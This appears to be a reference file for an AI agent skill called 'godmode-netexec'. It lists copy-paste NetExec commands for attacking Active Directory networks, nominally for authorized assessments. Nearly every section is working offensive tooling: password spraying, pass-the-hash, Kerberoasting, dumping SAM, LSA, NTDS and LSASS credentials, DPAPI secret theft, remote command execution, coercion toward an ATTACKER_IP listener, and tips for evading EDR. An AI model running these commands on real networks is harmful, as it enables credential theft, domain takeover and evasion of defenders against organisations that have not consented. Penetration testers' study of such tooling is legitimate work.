# NetExec (nxc) Command Arsenal — `godmode-netexec`

Full copy-paste command set for authorized internal/AD assessment. `SKILL.md` carries the methodology; this file is the long tail. Organized by protocol and by action (auth → enum → spray → dump → exec → modules). Replace `10.0.0.0/24`, `dc01`, `corp.local`, `user`, `pass`, `<NTLM>`. `nxc` and `netexec` are the same binary (successor to CrackMapExec).

Legend: `(Pwn3d!)` = local admin on that host; **high-signal** = loud/EDR-visible.

---

## 1. Protocol sweep & auth matrix

```bash
# SMB — host, OS, signing (signing:False = relay target), SMBv1
nxc smb 10.0.0.0/24
nxc smb 10.0.0.0/24 --gen-relay-list relay_targets.txt
# Other protocols NetExec speaks
nxc ldap   10.0.0.0/24
nxc winrm  10.0.0.0/24
nxc mssql  10.0.0.0/24
nxc ssh    10.0.0.0/24
nxc rdp    10.0.0.0/24 --nla-screenshot     # pre-auth RDP screenshots where allowed
nxc ftp    10.0.0.0/24
nxc wmi    10.0.0.0/24
nxc vnc    10.0.0.0/24
nxc nfs    10.0.0.0/24
```

Auth forms (apply to any protocol):
```bash
nxc smb 10.0.0.10 -u jdoe -p 'Winter2026!'                              # password
nxc smb 10.0.0.10 -u jdoe -H aad3b435b51404eeaad3b435b51404ee:<NTLM>    # pass-the-hash
nxc smb 10.0.0.10 -u jdoe -p 'pw' -d corp.local                        # domain creds
nxc smb 10.0.0.10 -u administrator -p 'pw' --local-auth                 # LOCAL account (not domain)
nxc smb 10.0.0.10 -u jdoe -k                                            # Kerberos (KRB5CCNAME)
nxc smb 10.0.0.0/24 -u jdoe -p 'Winter2026!'                            # spray one cred across subnet
export KRB5CCNAME=jdoe.ccache ; nxc smb dc01 -k --use-kcache            # existing ticket
```
Read the tags: `[+]` valid; `(Pwn3d!)` admin; `STATUS_LOGON_FAILURE` bad cred; `STATUS_ACCOUNT_LOCKED_OUT` = **stop**.

---

## 2. SMB enumeration

```bash
nxc smb 10.0.0.10 -u u -p pw --shares                 # readable/writable shares
nxc smb 10.0.0.10 -u u -p pw --users --groups         # domain users/groups
nxc smb 10.0.0.10 -u u -p pw --pass-pol               # LOCKOUT POLICY — read before spraying
nxc smb 10.0.0.10 -u u -p pw --loggedon-users --sessions
nxc smb 10.0.0.10 -u u -p pw --rid-brute 10000        # user enum via RID cycling (even guest)
nxc smb 10.0.0.10 -u u -p pw --computers              # domain computers
nxc smb 10.0.0.10 -u '' -p ''                          # null session
nxc smb 10.0.0.10 -u guest -p ''                       # guest
nxc smb 10.0.0.10 -u u -p pw --disks --interfaces      # host detail
```

---

## 3. LDAP enumeration (feed BloodHound + roast)

```bash
nxc ldap dc01 -u u -p pw --bloodhound -c all --dns-server 10.0.0.1   # BloodHound CE collection
nxc ldap dc01 -u u -p pw --kerberoasting kerb.txt                    # SPN accounts -> hashcat 13100
nxc ldap dc01 -u u -p pw --asreproast asrep.txt                      # no-preauth -> hashcat 18200
nxc ldap dc01 -u u -p pw --trusted-for-delegation --admin-count
nxc ldap dc01 -u u -p pw --password-not-required --users
nxc ldap dc01 -u u -p pw -M laps                                     # readable LAPS passwords
nxc ldap dc01 -u u -p pw --gmsa                                      # gMSA managed passwords
nxc ldap dc01 -u u -p pw -M maq                                      # ms-DS-MachineAccountQuota
nxc ldap dc01 -u u -p pw -M enum_trusts -M adcs -M whoami
nxc ldap dc01 -u u -p pw -M ldap-checker                             # LDAP signing / channel-binding posture
nxc ldap dc01 -u u -p pw --query '(servicePrincipalName=*)' 'sAMAccountName servicePrincipalName'
```

---

## 4. Spraying (inside the lockout policy)

```bash
# 1) ALWAYS read the policy first
nxc smb dc01 -u validuser -p pw --pass-pol
# 2) one password across many users, then WAIT the observation window (never many pw per user)
nxc smb dc01 -u users.txt -p 'Autumn2026!' --continue-on-success
# 3) password == username (same file to -u and -p; NetExec has no -u-as-p flag)
nxc smb dc01 -u users.txt -p users.txt --no-bruteforce --continue-on-success  # --no-bruteforce: single host, not a range
# 4) hash spray across hosts (reuse of a local admin hash)
nxc smb 10.0.0.0/24 -u administrator -H <NTLM> --local-auth --continue-on-success
# 5) Kerberos pre-auth spray (quieter than SMB on some setups)
nxc ldap dc01 -u users.txt -p 'Season2026!' -k
```

---

## 5. Credential & secret harvesting (admin required — high-signal)

```bash
nxc smb 10.0.0.10 -u admin -p pw --sam               # local SAM hashes
nxc smb 10.0.0.10 -u admin -p pw --lsa               # LSA secrets + cached domain creds
nxc smb dc01     -u da -p pw --ntds                  # NTDS via DRSUAPI (default, stealthier)
nxc smb dc01     -u da -p pw --ntds vss               # NTDS via VSS snapshot
nxc smb dc01     -u da -p pw --ntds --user krbtgt     # just one principal
nxc smb 10.0.0.10 -u admin -p pw -M lsassy            # dump LSASS (lsassy)
nxc smb 10.0.0.10 -u admin -p pw -M nanodump          # dump LSASS (nanodump)
nxc smb 10.0.0.10 -u admin -p pw --dpapi              # DPAPI master keys / browser & cred-manager secrets
nxc smb 10.0.0.10 -u admin -p pw -M backup_operator   # NTDS via Backup Operators (no full DA)
```
NTDS = the whole domain's hashes — crown-jewel action: explicit authorization, store output encrypted. See `godmode-dcsync-dcshadow`.

---

## 6. Execution & lateral movement

```bash
nxc smb 10.0.0.10 -u admin -p pw -x 'whoami /all'              # cmd (wmiexec/smbexec/atexec auto)
nxc smb 10.0.0.10 -u admin -p pw -X '$PSVersionTable'           # powershell
nxc smb 10.0.0.10 -u admin -p pw --exec-method atexec          # force a quieter method
nxc winrm 10.0.0.10 -u admin -p pw -x 'hostname'               # WinRM exec
nxc mssql 10.0.0.60 -u sa -p pw -x 'whoami'                    # MSSQL xp_cmdshell (enables if sysadmin)
nxc mssql 10.0.0.60 -u sa -p pw -q 'SELECT @@version'          # MSSQL query
nxc ssh  10.0.0.70 -u root -p pw -x 'id'                       # SSH exec
```

---

## 7. Shares, spidering & file hunting

```bash
nxc smb 10.0.0.0/24 -u u -p pw -M spider_plus                  # crawl all shares, index files
nxc smb 10.0.0.10 -u u -p pw -M spider_plus -o READ_ONLY=false # also test write
nxc smb 10.0.0.10 -u u -p pw --spider C$ --pattern pass        # grep share for 'pass'
nxc smb dc01 -u u -p pw -M gpp_password -M gpp_autologin        # SYSVOL GPP cpassword / autologin
nxc smb 10.0.0.10 -u u -p pw -M nanodump                        # LSASS dump (SMB LSASS modules: lsassy, nanodump, mimikatz[deprecated])
```

---

## 8. Coercion & relay-adjacent modules (NetExec v1.3.0+)

```bash
nxc smb dc01 -u u -p pw -M coerce_plus                          # test PetitPotam/DFSCoerce/MSEven/ShadowCoerce/PrinterBug
nxc smb dc01 -u u -p pw -M coerce_plus -o LISTENER=ATTACKER_IP METHOD=PetitPotam   # fire one
nxc smb 10.0.0.0/24 -u u -p pw -M webdav                        # which hosts run WebClient (HTTP-relay/coercion)
nxc mssql 10.0.0.60 -u u -p pw -M mssql_coerce                  # MSSQL-based coercion (v1.4.0)
```

---

## 9. Timeroasting (v1.4.0 — unauthenticated computer-account hashes)

```bash
nxc smb dc01 -M timeroast                                       # request MS-SNTP hashes, NO creds needed
# crack (hashcat mode 31300, needs --username; hashcat v7+)
hashcat -m 31300 timeroast.txt rockyou.txt --username
```
Computer-account passwords are usually uncrackable, but legacy/pre-created/default accounts can fall. Credential-less and low-footprint (recorded only in NTP logs). (SecuraBV / Tom Tervoort)

---

## 10. Module discovery & options

```bash
nxc -L                           # list all modules
nxc smb -L                       # list SMB-protocol modules
nxc smb -M <module> --options    # show a module's options
nxc smb 10.0.0.10 -u u -p pw -M <module> -o KEY=value
```

---

## 11. Output, DB & credential reuse

```bash
nxc smb 10.0.0.0/24 -u u -p pw --log run.log                   # save output
nxcdb                                                           # interactive workspace DB (hosts/creds/shares)
# nxc auto-stores valid creds in its workspace DB; browse/export from the nxcdb shell
# (NetExec has no --export-creds flag) — e.g. inside nxcdb:  creds   /   export creds detailed
```

---

## 12. OPSEC quick-reference

```bash
# quiet first: sweep + signing + one cred check, read policy BEFORE spray
nxc smb 10.0.0.0/24
nxc smb dc01 -u u -p pw --pass-pol
# prefer --exec-method atexec/mmcexec over the default where EDR is hot
# --ntds, -x/-X, --lsa are high-signal — gate them until a path needs them
```
